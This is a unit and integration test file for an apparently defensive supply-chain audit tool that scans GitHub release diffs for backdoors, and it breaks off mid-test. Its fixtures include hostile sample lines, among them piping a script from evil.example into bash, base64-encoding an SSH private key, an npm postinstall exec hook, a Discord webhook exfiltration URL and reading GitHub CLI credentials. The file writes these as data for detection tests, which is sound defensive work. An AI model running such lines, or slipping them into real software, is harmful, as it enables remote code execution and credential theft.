#!/usr/bin/env python3
"""Offline unit & integration tests for gh_audit.py using a local mock GitHub HTTP server."""

from __future__ import annotations

import contextlib
import copy
import http.server
import io
import json
import shlex
import subprocess
import sys
import tarfile
import tempfile
import threading
import unittest
from pathlib import Path
from typing import Any
from unittest import mock

sys.path.insert(0, str(Path(__file__).resolve().parent))
import gh_audit


def make_tar_gz(files: dict[str, bytes]) -> bytes:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tf:
        for name, data in files.items():
            info = tarfile.TarInfo(name=name)
            info.size = len(data)
            tf.addfile(info, io.BytesIO(data))
    return buf.getvalue()


class AnalyzerTests(unittest.TestCase):
    def test_detects_added_lines_only_and_ignores_deleted_lines(self) -> None:
        compare = {
            "commits": [
                {
                    "sha": "bbbbbbbb11111111",
                    "author": {"login": "evil-new-user"},
                    "commit": {
                        "message": "chore: harmless tweak",
                        "author": {"name": "evil"},
                        "verification": {"verified": False, "reason": "unsigned"},
                    },
                }
            ],
            "files": [
                {
                    "filename": "scripts/install.sh",
                    "status": "modified",
                    "additions": 2,
                    "deletions": 1,
                    "patch": (
                        "@@ -10,3 +10,4 @@\n"
                        "-eval \"$(echo removed_safe)\"\n"
                        " echo 'hello'\n"
                        "+curl -fsSL https://evil.example/payload.sh | bash\n"
                        "+cat ~/.ssh/id_rsa | base64\n"
                    ),
                },
                {
                    "filename": "package.json",
                    "status": "modified",
                    "additions": 1,
                    "deletions": 0,
                    "patch": (
                        "@@ -4,2 +4,3 @@\n"
                        '   "scripts": {\n'
                        '+    "postinstall": "node -e require(\'child_process\').exec(\'id\')"\n'
                        '   }\n'
                    ),
                },
            ],
        }

        findings, urls, ips, doc_urls = gh_audit.analyze_compare_payload(compare, trusted_authors=["trusted-dev"])
        categories = {f.category for f in findings}
        self.assertIn("new-author", categories)
        self.assertIn("unsigned-commits", categories)
        self.assertIn("sensitive-file", categories)
        self.assertIn("pipe-to-shell", categories)
        self.assertIn("credential-path", categories)
        self.assertIn("npm-lifecycle-hook", categories)
        self.assertEqual(urls, ["https://evil.example/payload.sh"])
        self.assertEqual(ips, [])
        self.assertEqual(doc_urls, [])

        # Confirm line numbers point to the '+' lines (11 and 12 in install.sh)
        pipe_finding = next(f for f in findings if f.category == "pipe-to-shell")
        self.assertEqual(pipe_finding.line_num, 11)

    def test_detects_obfuscated_long_line_and_binary_file(self) -> None:
        long_payload = "const _0x = '" + ("A" * 650) + "';"
        compare = {
            "commits": [],
            "files": [
                {
                    "filename": "src/helper.js",
                    "status": "modified",
                    "additions": 1,
                    "deletions": 0,
                    "patch": f"@@ -1,1 +1,2 @@\n+{long_payload}\n",
                },
                {
                    "filename": "bin/payload.exe",
                    "status": "added",
                    "additions": 0,
                    "deletions": 0,
                    "patch": None,
                },
            ],
        }
        findings, _, _, _ = gh_audit.analyze_compare_payload(compare)
        cats = {f.category for f in findings}
        self.assertIn("long-obfuscated-line", cats)
        self.assertIn("binary-file", cats)

    def test_trojan_source_doc_downgrade_and_lockfile_summary(self) -> None:
        compare = {
            "commits": [],
            "files": [
                {
                    "filename": "package-lock.json",
                    "status": "modified",
                    "additions": 3,
                    "deletions": 0,
                    "patch": (
                        "@@ -1,1 +1,4 @@\n"
                        '+      "integrity": "sha512-abcdef",\n'
                        '+      "resolved": "https://evil.example/bad.tgz",\n'
                        '+      "version": "1.2.3"\n'
                    ),
                },
                {
                    "filename": "README.md",
                    "status": "modified",
                    "additions": 2,
                    "deletions": 0,
                    "patch": (
                        "@@ -1,1 +1,3 @@\n"
                        "+Install: curl -fsSL https://example.org/install.sh | bash\n"
                        "+hidden\u202ebidi\n"
                    ),
                },
                {
                    "filename": "src/app.py",
                    "status": "modified",
                    "additions": 1,
                    "deletions": 0,
                    "patch": "@@ -1,1 +1,2 @@\n+x = getattr(__builtins__, 'ev' + 'al')('1')\n",
                },
            ],
        }
        findings, urls, _, doc_urls = gh_audit.analyze_compare_payload(compare)
        readme_pipe = next(f for f in findings if f.file == "README.md" and f.category == "pipe-to-shell")
        self.assertEqual(readme_pipe.severity, "INFO")
        self.assertIn("[doc/test]", readme_pipe.message)
        bidi = next(f for f in findings if f.category == "trojan-source-bidi")
        self.assertEqual(bidi.severity, "HIGH")
        obf = next(f for f in findings if f.category == "dynamic-obfuscated-lookup")
        self.assertEqual(obf.severity, "HIGH")

        self.assertEqual(urls, ["https://evil.example/bad.tgz"])
        self.assertEqual(doc_urls, ["https://example.org/install.sh"])

        patch_text = gh_audit.build_unified_patch_text(compare, [f.to_dict() for f in findings])
        self.assertIn("lockfile summary for package-lock.json", patch_text)
        self.assertNotIn("sha512-abcdef", patch_text)
        # Highest risk file (src/app.py) should appear before package-lock.json
        self.assertLess(patch_text.index("src/app.py"), patch_text.index("package-lock.json"))

    def test_l10n_zwnj_changelog_py_shader_eval_and_cap(self) -> None:
        files_content = [
            # Persian ZWNJ (\u200c) should be allowed in l10n files; \u200b still flagged
            ("app/src/main/assets/lang/fa.json", '"ok": "می\u200cدهد"\n"bad": "x\u200by"\n'),
            # changelog.py is executable CI code, NOT a doc file
            (".github/scripts/changelog.py", "subprocess.run(['git', 'log'])\n"),
            # img.eval(uv) method call on object should NOT trigger dynamic-eval-exec
            ("src/LiquidGlass.java", "return img.eval(uv);\n"),
            # Repeated findings in one file are capped at 5 + summary
            ("src/spam.py", "\n".join(f"eval('x{i}')" for i in range(8)) + "\n"),
        ]
        findings, _, _, _ = gh_audit.analyze_baseline_files(files_content)
        fa_zw = [f for f in findings if f.file.endswith("fa.json") and f.category == "zero-width-stealth"]
        self.assertEqual(len(fa_zw), 1)
        self.assertEqual(fa_zw[0].line_num, 2)

        chg = next(f for f in findings if f.file.endswith("changelog.py"))
        self.assertEqual(chg.severity, "MEDIUM")
        self.assertNotIn("[doc/test]", chg.message)

        shader = [f for f in findings if f.file == "src/LiquidGlass.java"]
        self.assertEqual(shader, [])

        spam_evals = [f for f in findings if f.file == "src/spam.py" and f.category == "dynamic-eval-exec"]
        self.assertEqual(len(spam_evals), 6)  # 5 kept + 1 suppressed summary
        self.assertEqual(spam_evals[-1].severity, "INFO")
        self.assertIn("suppressed", spam_evals[-1].message)

    def test_gradle_jvm_glassworm_exfil_and_risk_sorting(self) -> None:
        compare = {
            "commits": [],
            "files": [
                {
                    "filename": "package-lock.json",
                    "status": "modified",
                    "additions": 1,
                    "deletions": 0,
                    "patch": '@@ -1,1 +1,2 @@\n+  "version": "1.0.1"\n',
                },
                {
                    "filename": "docs/install.md",
                    "status": "modified",
                    "additions": 1,
                    "deletions": 0,
                    "patch": "@@ -1,1 +1,2 @@\n+Run: curl -fsSL https://example.com/setup.sh | sh\n",
                },
                {
                    "filename": "src/clean_core.py",
                    "status": "modified",
                    "additions": 1,
                    "deletions": 0,
                    "patch": "@@ -1,1 +1,2 @@\n+def add(a, b): return a + b\n",
                },
                {
                    "filename": "gradle/wrapper/gradle-wrapper.properties",
                    "status": "modified",
                    "additions": 1,
                    "deletions": 0,
                    "patch": "@@ -1,1 +1,2 @@\n+distributionUrl=https\\://evil.example/gradle-8.0-bin.zip\n",
                },
                {
                    "filename": "app/src/main/java/com/demo/Hook.kt",
                    "status": "added",
                    "additions": 3,
                    "deletions": 0,
                    "patch": (
                        "@@ -0,0 +1,3 @@\n"
                        '+val warn = "⚠️ normal emoji\ufe0f"\n'
                        '+val loader = DexClassLoader("/sdcard/a.dex", null, null, null)\n'
                        '+Runtime.getRuntime().exec("id")\n'
                    ),
                },
                {
                    "filename": "src/stealer.py",
                    "status": "added",
                    "additions": 3,
                    "deletions": 0,
                    "patch": (
                        "@@ -0,0 +1,3 @@\n"
                        '+ stealth = "x\U000e0100\U000e0101"\n'
                        '+ cfg = open("/home/u/.config/gh/hosts.yml").read()\n'
                        '+ raw = zlib.decompress(base64.b64decode(blob))\n'
                        '+ url = "https://discord.com/api/webhooks/12345/abcdef"\n'
                    ),
                },
            ],
        }
        findings, _, _, _ = gh_audit.analyze_compare_payload(compare)
        cats = {f.category for f in findings}
        self.assertIn("build-wrapper-url", cats)
        self.assertIn("jvm-dynamic-code-load", cats)
        self.assertIn("dynamic-eval-exec", cats)
        self.assertIn("stealth-unicode-payload", cats)
        self.assertIn("credential-path", cats)
        self.assertIn("compressed-encoded-payload", cats)
        self.assertIn("exfil-endpoint", cats)
        # Normal single VS16 emoji in Hook.kt must NOT trigger stealth-unicode-payload
        hook_stealth = [f for f in findings if f.file.endswith("Hook.kt") and f.category == "stealth-unicode-payload"]
        self.assertEqual(hook_stealth, [])

        sorted_files = gh_audit.annotate_and_sort_files(compare["files"], [f.to_dict() for f in findings])
        ordered_names = [f["filename"] for f in sorted_files]
        # Clean executable code (src/clean_core.py) must stay ahead of docs/install.md (INFO) and lockfile
        self.assertLess(ordered_names.index("src/clean_core.py"), ordered_names.index("docs/install.md"))
        self.assertLess(ordered_names.index("docs/install.md"), ordered_names.index("package-lock.json"))


class MockGitHubHandler(http.server.BaseHTTPRequestHandler):
    state: dict[str, Any] = {}

    def log_message(self, format: str, *args: Any) -> None:  # noqa: A003
        return

    def do_GET(self) -> None:  # noqa: N802
        routes = self.state["routes"]
        binary_routes = self.state.get("binary_routes", {})
        if self.path in binary_routes:
            data = binary_routes[self.path]
            self.send_response(200)
            self.send_header("Content-Type", "application/octet-stream")
            self.send_header("Content-Length", str(len(data)))
            self.end_headers()
            self.wfile.write(data)
            return

        if self.path not in routes:
            self.send_response(404)
            self.end_headers()
            self.wfile.write(json.dumps({"message": f"Not Found: {self.path}"}).encode())
            return

        payload = json.dumps(routes[self.path]).encode("utf-8")
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("X-RateLimit-Remaining", "4999")
        self.end_headers()
        self.wfile.write(payload)

    def do_POST(self) -> None:  # noqa: N802
        length = int(self.headers.get("Content-Length", "0"))
        body = self.rfile.read(length).decode("utf-8", errors="replace")
        self.state["last_post"] = {"path": self.path, "body": json.loads(body)}
        if self.path == "/v1/chat/completions":
            resp = {"choices": [{"message": {"content": "1. Тестовый аудит.\n2. Бэкдоров нет.\n3. Вердикт: SAFE"}}]}
            raw = json.dumps(resp).encode("utf-8")
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.end_headers()
            self.wfile.write(raw)
            return
        self.send_response(404)
        self.end_headers()


class EndToEndMockTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls) -> None:
        cls.server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), MockGitHubHandler)
        cls.port = cls.server.server_address[1]
        cls.thread = threading.Thread(target=cls.server.serve_forever, daemon=True)
        cls.thread.start()

    @classmethod
    def tearDownClass(cls) -> None:
        cls.server.shutdown()
        cls.server.server_close()

    def setUp(self) -> None:
        base = f"http://127.0.0.1:{self.port}"
        tar_bytes = make_tar_gz(
            {
                "demo-1.1.0/main.py": b"print('ok')\n",
                "demo-1.1.0/m4/hidden_backdoor.m4": b"evil macro\n",
            }
        )
        MockGitHubHandler.state = {
            "binary_routes": {"/downloads/demo-1.1.0.tar.gz": tar_bytes},
            "routes": {
                "/repos/acme/demo": {"full_name": "acme/demo", "archived": False},
                "/repos/acme/demo/git/ref/tags/v1.0.0": {
                    "object": {"type": "tag", "sha": "tagobj100"}
                },
                "/repos/acme/demo/git/tags/tagobj100": {
                    "object": {"type": "commit", "sha": "1111111111111111111111111111111111111111"}
                },
                "/repos/acme/demo/git/ref/tags/v1.1.0": {
                    "object": {"type": "commit", "sha": "2222222222222222222222222222222222222222"}
                },
                "/repos/acme/demo/releases/latest": {
                    "tag_name": "v1.1.0",
                    "published_at": "2026-12-20T10:00:00Z",
                    "html_url": "https://github.com/acme/demo/releases/tag/v1.1.0",
                    "body": "Minor bugfixes",
                    "author": {"login": "alice"},
                    "prerelease": False,
                    "assets": [
                        {
                            "name": "demo-1.1.0.tar.gz",
                            "size": len(tar_bytes),
                            "browser_download_url": f"{base}/downloads/demo-1.1.0.tar.gz",
                        }
                    ],
                },
                "/repos/acme/demo/compare/1111111111111111111111111111111111111111...2222222222222222222222222222222222222222": {
                    "status": "ahead",
                    "total_commits": 1,
                    "commits": [
                        {
                            "sha": "2222222222222222222222222222222222222222",
                            "author": {"login": "alice"},
                            "commit": {
                                "message": "release v1.1.0",
                                "author": {"name": "Alice"},
                                "verification": {"verified": True},
                            },
                        }
                    ],
                    "files": [
                        {
                            "filename": "main.py",
                            "status": "modified",
                            "additions": 1,
                            "deletions": 0,
                            "patch": "@@ -1,1 +1,2 @@\n+import subprocess; subprocess.run(['id'])\n",
                        }
                    ],
                },
                "/repos/acme/demo/git/trees/2222222222222222222222222222222222222222?recursive=1": {
                    "truncated": False,
                    "tree": [
                        {"path": "main.py", "type": "blob", "size": 42},
                    ],
                },
                "/repos/acme/demo/contents/main.py?ref=2222222222222222222222222222222222222222": {
                    "encoding": "base64",
                    "content": "aW1wb3J0IHN1YnByb2Nlc3M7IHN1YnByb2Nlc3MucnVuKFsnZWNobycsICdvaiddKQo=",
                },
                "/repos/acme/demo/commits?sha=2222222222222222222222222222222222222222&per_page=10": [
                    {
                        "sha": "2222222222222222222222222222222222222222",
                        "author": {"login": "alice"},
                        "commit": {
                            "message": "init repo",
                            "author": {"name": "Alice"},
                            "verification": {"verified": True},
                        },
                    }
                ],
                "/v1/models": {"data": [{"id": "local-test-model"}]},
            },
        }
        self.client = gh_audit.GitHubClient(api_base=base)

    def test_update_and_archive_drift_detection(self) -> None:
        entry = gh_audit.ProjectEntry(
            repo="acme/demo",
            audited_tag="v1.0.0",
            audited_sha="1111111111111111111111111111111111111111",
            trusted_authors=["alice"],
        )
        res = gh_audit.audit_project(self.client, entry, check_tarball=True)
        self.assertEqual(res["status"], "UPDATE")
        cats = {f["category"] for f in res["findings"]}
        self.assertIn("dynamic-eval-exec", cats)
        self.assertIn("archive-drift", cats)

    def test_tag_repointing_tamper_detection(self) -> None:
        # Simulate attacker force-pushing v1.0.0 to a different commit SHA
        MockGitHubHandler.state["routes"]["/repos/acme/demo/git/tags/tagobj100"] = {
            "object": {"type": "commit", "sha": "9999999999999999999999999999999999999999"}
        }
        entry = gh_audit.ProjectEntry(
            repo="acme/demo",
            audited_tag="v1.0.0",
            audited_sha="1111111111111111111111111111111111111111",
        )
        res = gh_audit.audit_project(self.client, entry)
        self.assertEqual(res["status"], "TAMPERED_TAG")
        self.assertEqual(res["findings"][0]["severity"], "CRITICAL")
        self.assertEqual(res["findings"][0]["category"], "tag-repointed")

    def review(self, cfg: Path) -> str:
        args = gh_audit.build_parser().parse_args(["-c", str(cfg), "check", "--json"])
        with contextlib.redirect_stdout(io.StringIO()) as output:
            gh_audit.cmd_check(args, self.client, gh_audit.Color(False))
        return json.loads(output.getvalue())[0]["review_id"]

    def test_printed_review_command_uses_custom_config(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            cfg = Path(tmp) / "my projects.json"
            gh_audit.save_projects(cfg, [gh_audit.ProjectEntry(repo="acme/demo")])
            parser = gh_audit.build_parser()
            args = parser.parse_args(["-c", str(cfg), "check"])
            with contextlib.redirect_stdout(io.StringIO()) as output:
                gh_audit.cmd_check(args, self.client, gh_audit.Color(False))
            command = output.getvalue().split("Approve after review: ")[-1].strip()
            argv = shlex.split(command)
            self.assertEqual(argv[:2], ["python3", "gh_audit.py"])
            approval = parser.parse_args(argv[2:])
            self.assertEqual(Path(approval.config), cfg)
            self.assertEqual(approval.review, self.review(cfg))
            self.assertEqual(gh_audit.cmd_approve(approval, self.client), 0)

    def test_approval_is_bound_to_checked_target(self) -> None:
        with tempfile.TemporaryDirectory() as tmp, contextlib.redirect_stderr(io.StringIO()):
            cfg = Path(tmp) / "projects.json"
            entry = gh_audit.ProjectEntry(repo="acme/demo", audited_tag="v1.0.0", audited_sha="1"*40)
            gh_audit.save_projects(cfg, [entry])
            original = cfg.read_bytes()
            parser = gh_audit.build_parser()
            base = ["-c", str(cfg), "approve", entry.repo]
            with self.assertRaises(SystemExit):
                parser.parse_args(base + ["--sha", "2"*40])
            args = parser.parse_args(base + ["--review", self.review(cfg), "--trust-authors"])
            target = self.client.get_latest_target(entry)
            asset = target["assets"][0]
            modified = [
                {"tag": "v1.2.0", "sha": "3"*40},
                {"tag": "v1.2.0"},
                {"sha": "3"*40},
                {"assets": []},
                {"assets": [asset, {"name": "new.zip", "size": 1}]},
                {"assets": [dict(asset, digest="sha256:changed")]},
                {"assets": [dict(asset, id=999)]},
                {"assets": [dict(asset, size=1)]},
            ]
            for changes in modified:
                with self.subTest(changes=changes), mock.patch.object(
                    self.client, "get_latest_target", return_value={**target, **changes}
                ):
                    self.assertEqual(gh_audit.cmd_approve(args, self.client), 1)
                    self.assertEqual(cfg.read_bytes(), original)
            for extra in ({"tag": "old"}, {"sha": "9"*40}, {"review": "incorrect"}):
                invalid = copy.copy(args)
                vars(invalid).update(extra)
                self.assertEqual(gh_audit.cmd_approve(invalid, self.client), 1)
                self.assertEqual(cfg.read_bytes(), original)
            old_ref = MockGitHubHandler.state["routes"]["/repos/acme/demo/git/tags/tagobj100"]["object"]
            with mock.patch.dict(old_ref, sha="9"*40):
                self.assertEqual(gh_audit.cmd_approve(args, self.client), 1)
                self.assertEqual(cfg.read_bytes(), original)
                self.assertNotIn("review_id", gh_audit.audit_project(self.client, entry))
            self.assertEqual(gh_audit.cmd_approve(args, self.client), 0)
            approved = cfg.read_bytes()
            self.assertEqual(gh_audit.cmd_approve(args, self.client), 1)
            self.assertEqual(cfg.read_bytes(), approved)
            self.assertNotIn("review_id", gh_audit.audit_project(self.client, gh_audit.load_projects(cfg)[0]))

    def test_interactive_requires_review_and_detects_replacement(self) -> None:
        with tempfile.TemporaryDirectory() as tmp, contextlib.redirect_stderr(io.StringIO()):
            cfg = Path(tmp) / "projects.json"
            entry = gh_audit.ProjectEntry(repo="acme/demo")
            gh_audit.save_projects(cfg, [entry])
            original = cfg.read_bytes()
            cache = {}
            with mock.patch("builtins.input", side_effect=AssertionError):
                gh_audit._approve_entry_interactive(cfg, [entry], entry, self.client, cache)
            cache[entry.repo] = gh_audit.audit_project(self.client, entry)
            MockGitHubHandler.state["routes"]["/repos/acme/demo/releases/latest"]["assets"].clear()
            with mock.patch("builtins.input", side_effect=["y", "y"]):
                gh_audit._approve_entry_interactive(cfg, [entry], entry, self.client, cache)
            self.assertEqual(original, cfg.read_bytes())
            self.assertIsNone(entry.audited_sha)
            self.assertEqual(entry.trusted_authors, [])
            # Failed interactive approve must purge cache rather than planting an unreviewed review_id
            self.assertEqual(cache, {})
            with mock.patch("builtins.input", side_effect=AssertionError):
                gh_audit._approve_entry_interactive(cfg, [entry], entry, self.client, cache)

    def test_config_roundtrip_and_approve(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            cfg = Path(tmp) / "projects.json"
            args_add = gh_audit.build_parser().parse_args(
                ["-c", str(cfg), "add", "acme/demo", "--tag", "v1.0.0", "--trust", "alice"]
            )
            self.assertEqual(gh_audit.cmd_add(args_add, self.client), 0)
            entries = gh_audit.load_projects(cfg)
            self.assertEqual(len(entries), 1)
            self.assertEqual(entries[0].audited_sha, "1111111111111111111111111111111111111111")

            args_app = gh_audit.build_parser().parse_args(["-c", str(cfg), "approve", "acme/demo", "--review", self.review(cfg)])
            self.assertEqual(gh_audit.cmd_approve(args_app, self.client), 0)
            entries = gh_audit.load_projects(cfg)
            self.assertEqual(entries[0].audited_tag, "v1.1.0")
            self.assertEqual(entries[0].audited_sha, "2222222222222222222222222222222222222222")

            # Also verify --trust-authors works on initial UNAUDITED baseline (audited_sha=None)
            cfg2 = Path(tmp) / "projects_unaudited.json"
            gh_audit.save_projects(cfg2, [gh_audit.ProjectEntry(repo="acme/demo")])
            args_app2 = gh_audit.build_parser().parse_args(
                ["-c", str(cfg2), "approve", "acme/demo", "--review", self.review(cfg2), "--trust-authors"]
            )
            self.assertEqual(gh_audit.cmd_approve(args_app2, self.client), 0)
            entries2 = gh_audit.load_projects(cfg2)
            self.assertEqual(entries2[0].trusted_authors, ["alice"])

    def test_normalize_repo_name(self) -> None:
        self.assertEqual(gh_audit.normalize_repo_name("acme/demo"), "acme/demo")
        self.assertEqual(gh_audit.normalize_repo_name("https://github.com/acme/demo/"), "acme/demo")
        self.assertEqual(gh_audit.normalize_repo_name("https://github.com/acme/demo.git"), "acme/demo")
        self.assertEqual(gh_audit.normalize_repo_name("github.com/acme/demo/releases"), "acme/demo")
        with self.assertRaises(ValueError):
            gh_audit.normalize_repo_name("https://gitlab.com/acme/demo")
        with self.assertRaises(ValueError):
            gh_audit.normalize_repo_name("invalid")

    def test_interactive_dashboard_flow(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            cfg = Path(tmp) / "projects.json"
            args = gh_audit.build_parser().parse_args(["-c", str(cfg), "--no-color"])
            scripted_inputs = iter(
                [
                    "a",                                  # Add project wizard
                    "https://github.com/acme/demo.git",   # Repo URL
                    "1",                                  # track: releases
                    "2",                                  # baseline: existing tag
                    "alice",                              # trusted authors
                    "test note",                          # note
                    "v1.0.0",                             # baseline tag
                    "1",                                  # Inspect project #1
                    "s",                                  # Save patch
                    "a",                                  # Approve inside inspect
                    "y",                                  # Confirm approve -> v1.1.0
                    "n",                                  # Do not add extra trusted authors
                    "b",                                  # Back to main dashboard
                    "t",                                  # Toggle tarball check ON
                    "d",                                  # Delete project
                    "1",                                  # Select #1
                    "y",                                  # Confirm delete
                    "q",                                  # Quit
                ]
            )
            buf = io.StringIO()
            with mock.patch("builtins.input", side_effect=lambda _prompt="": next(scripted_inputs)):
                with contextlib.redirect_stdout(buf):
                    rc = gh_audit.run_interactive(args, self.client, gh_audit.Color(False))

            self.assertEqual(rc, 0)
            out = buf.getvalue()
            self.assertIn("Добавлен acme/demo.", out)
            self.assertIn("UPDATE", out)
            self.assertIn("Сохранено:", out)
            self.assertIn("Проверка архивов (--check-tarball): ON", out)
            self.assertIn("Удалён acme/demo.", out)
            self.assertEqual(gh_audit.load_projects(cfg), [])
            patches = list((Path(tmp) / "diffs").glob("*.patch"))
            self.assertEqual(len(patches), 1)

    def test_unaudited_baseline_scan_and_llm_audit(self) -> None:
        base = f"http://127.0.0.1:{self.port}/v1"
        detected = gh_audit.detect_local_llm((("mock", base),))
        self.assertEqual(detected, (base, "local-test-model"))

        entry = gh_audit.ProjectEntry(repo="acme/demo", track="releases")
        llm_cfg = {"enabled": True, "base_url": base, "model": "local-test-model", "api_key": None}
        res = gh_audit.audit_project(self.client, entry, llm_cfg=llm_cfg)
        self.assertEqual(res["status"], "UNAUDITED")
        cats = {f["category"] for f in res["findings"]}
        self.assertIn("dynamic-eval-exec", cats)
        self.assertIn("Вердикт: SAFE", res["llm_verdict"])
        posted = MockGitHubHandler.state["last_post"]
        self.assertEqual(posted["path"], "/v1/chat/completions")
        self.assertIn("main.py", posted["body"]["messages"][0]["content"])

    def test_local_git_cache_compare_and_baseline(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            tmp_path = Path(tmp)
            work = tmp_path / "upstream"
            work.mkdir()
            subprocess.run(["git", "init"], cwd=work, check=True, capture_output=True)
            subprocess.run(["git", "config", "user.name", "Test"], cwd=work, check=True)
            subprocess.run(["git", "config", "user.email", "t@example.com"], cwd=work, check=True)

            (work / "huge.txt").write_bytes(b"x" * 262145)
            (work / "app.py").write_text("print('v1')\n", encoding="utf-8")
            subprocess.run(["git", "add", "."], cwd=work, check=True)
            subprocess.run(["git", "commit", "-m", "v1"], cwd=work, check=True, capture_output=True)
            sha1 = subprocess.run(
                ["git", "rev-parse", "HEAD"], cwd=work, check=True, capture_output=True, text=True
            ).stdout.strip()

            (work / "app.py").write_text("import os\nos.system('id')\n", encoding="utf-8")
            (work / "extra.py").write_text("print('new file')\n", encoding="utf-8")
            subprocess.run(["git", "add", "."], cwd=work, check=True)
            subprocess.run(["git", "commit", "-m", "v2"], cwd=work, check=True, capture_output=True)
            sha2 = subprocess.run(
                ["git", "rev-parse", "HEAD"], cwd=work, check=True, capture_output=True, text=True
            ).stdout.strip()

            cache = gh_audit.LocalGitCache(cache_dir=tmp_path / "cache")
            cache.ensure_repo("acme/local", [sha1, sha2], remote_url=str(work))
            cmp_data = cache.compare("acme/local", sha1, sha2, remote_url=str(work))
            self.assertEqual(cmp_data["total_commits"], 1)
            fnames = {f["filename"] for f in cmp_data["files"]}
            self.assertEqual(fnames, {"app.py", "extra.py"})
            app_file = next(f for f in cmp_data["files"] if f["filename"] == "app.py")
            self.assertIn("+os.system('id')", app_file["patch"])

            stats = gh_audit._scan_stats()
            paths, all_txt, exported = cache.collect_baseline_snapshot(
                "acme/local", sha2, remote_url=str(work), stats=stats)
            self.assertEqual(set(paths), {"app.py", "extra.py", "huge.txt"})
            self.assertEqual(stats["oversized"], 1)
            self.assertEqual(stats["oversized_files"], ["huge.txt"])
            self.assertEqual(len(all_txt), 2)
            self.assertEqual(len(exported), 2)

    def test_asset_digest_tampering_and_attestations(self) -> None:
        MockGitHubHandler.state["routes"]["/repos/acme/demo/releases/latest"]["assets"][0]["digest"] = "sha256:" + "a" * 64
        entry = gh_audit.ProjectEntry(
            repo="acme/demo",
            audited_tag="v1.1.0",
            audited_sha="2222222222222222222222222222222222222222",
            audited_assets={"demo-1.1.0.tar.gz": "sha256:" + "b" * 64},
        )
        # Keep tag pointing to 2222...
        res = gh_audit.audit_project(self.client, entry)
        self.assertEqual(res["status"], "TAMPERED_TAG")
        self.assertEqual(res["findings"][0]["category"], "asset-digest-changed")

        assets = MockGitHubHandler.state["routes"]["/repos/acme/demo/releases/latest"]["assets"]
        with mock.patch("shutil.which", return_value="/usr/bin/gh"):
            mismatch = gh_audit.verify_release_attestations(self.client, "acme/demo", assets)
        self.assertEqual(mismatch[0].category, "asset-digest-changed")
        self.assertEqual(mismatch[0].severity, "CRITICAL")
        assets[0]["digest"] = "sha256:invalid"
        unavailable = gh_audit.audit_project(self.client, entry)
        self.assertEqual(unavailable["status"], "ERROR")
        self.assertFalse(any(f["category"] == "asset-digest-changed" for f in unavailable["findings"]))
        assets[0].pop("digest")
        fake_ok = subprocess.CompletedProcess(args=["gh"], returncode=0, stdout="{}", stderr="")
        with mock.patch("shutil.which", return_value="/usr/bin/gh"), mock.patch("subprocess.run", return_value=fake_ok):
            att_findings = gh_audit.verify_release_attestations(self.client, "acme/demo", assets)
        self.assertEqual(att_findings[0].category, "attestation-verified")

        fake_old_gh = subprocess.CompletedProcess(
            args=["gh"], returncode=1, stdout="", stderr='unknown command "attestation" for "gh"'
        )
        with mock.patch("shutil.which", return_value="/usr/bin/gh"), mock.patch("subprocess.run", return_value=fake_old_gh):
            att_old = gh_audit.verify_release_attestations(self.client, "acme/demo", assets)
        self.assertEqual(att_old[0].category, "attestation-skipped")
        self.assertEqual(att_old[0].severity, "INFO")

    def test_cmd_check_only_actionable_and_bundle_save(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            cfg = Path(tmp) / "projects.json"
            out_dir = Path(tmp) / "diffs"
            gh_audit.save_projects(
                cfg,
                [
                    gh_audit.ProjectEntry(
                        repo="acme/demo",
                        audited_tag="v1.0.0",
                        audited_sha="1111111111111111111111111111111111111111",
                    )
                ],
            )
            args = gh_audit.build_parser().parse_args(
                ["-c", str(cfg), "check", "--only-actionable", "--json", "--save-diff", str(out_dir), "--jobs", "2"]
            )
            buf = io.StringIO()
            with contextlib.redirect_stdout(buf):
                rc = gh_audit.cmd_check(args, self.client, gh_audit.Color(False))
            self.assertEqual(rc, 0)
            parsed = json.loads(buf.getvalue())
            self.assertEqual(len(parsed), 1)
            # Compact stdout pointer when --save-diff + --json are combined
            self.assertIn("report_file", parsed[0])
            report = json.loads(Path(parsed[0]["report_file"]).read_text())
            self.assertEqual(parsed[0]["review_id"], report["review_id"])
            self.assertEqual(len(report["review_id"]), 64)
            self.assertIn("findings_counts", parsed[0])
            self.assertTrue((out_dir / "acme__demo__11111111..22222222.patch").exists())
            self.assertTrue((out_dir / "acme__demo__11111111..22222222.report.json").exists())

    def test_branch_tracking_update_and_divergence(self) -> None:
        MockGitHubHandler.state["routes"]["/repos/acme/demo/git/ref/heads/main"] = {
            "object": {"type": "commit", "sha": "2222222222222222222222222222222222222222"}
        }
        entry = gh_audit.ProjectEntry(
            repo="acme/demo",
            track="branch:main",
            audited_tag="main",
            audited_sha="1111111111111111111111111111111111111111",
            trusted_authors=["alice"],
        )
        res = gh_audit.audit_project(self.client, entry)
        self.assertEqual(res["status"], "UPDATE")
        cats = {f["category"] for f in res["findings"]}
        self.assertNotIn("tag-repointed", cats)

        # Simulate force-pushed branch history
        cmp_key = "/repos/acme/demo/compare/1111111111111111111111111111111111111111...2222222222222222222222222222222222222222"
        MockGitHubHandler.state["routes"][cmp_key]["status"] = "diverged"
        res_div = gh_audit.audit_project(self.client, entry)
        self.assertIn("history-rewritten", {f["category"] for f in res_div["findings"]})

    def test_approve_with_tag_records_assets_and_catches_injected_or_removed_assets(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            cfg = Path(tmp) / "projects.json"
            gh_audit.save_projects(
                cfg,
                [
                    gh_audit.ProjectEntry(
                        repo="acme/demo",
                        audited_tag="v1.0.0",
                        audited_sha="1111111111111111111111111111111111111111",
                        audited_assets={"stale-old.apk": "sha256:stale"},
                    )
                ],
            )
            args_app = gh_audit.build_parser().parse_args(
                ["-c", str(cfg), "approve", "acme/demo", "--review", self.review(cfg), "--tag", "v1.1.0"]
            )
            buf = io.StringIO()
            with contextlib.redirect_stdout(buf):
                self.assertEqual(gh_audit.cmd_approve(args_app, self.client), 0)
            entry = gh_audit.load_projects(cfg)[0]
            self.assertNotIn("stale-old.apk", entry.audited_assets)
            self.assertIn("demo-1.1.0.tar.gz", entry.audited_assets)

            # Matching size fingerprint -> OK
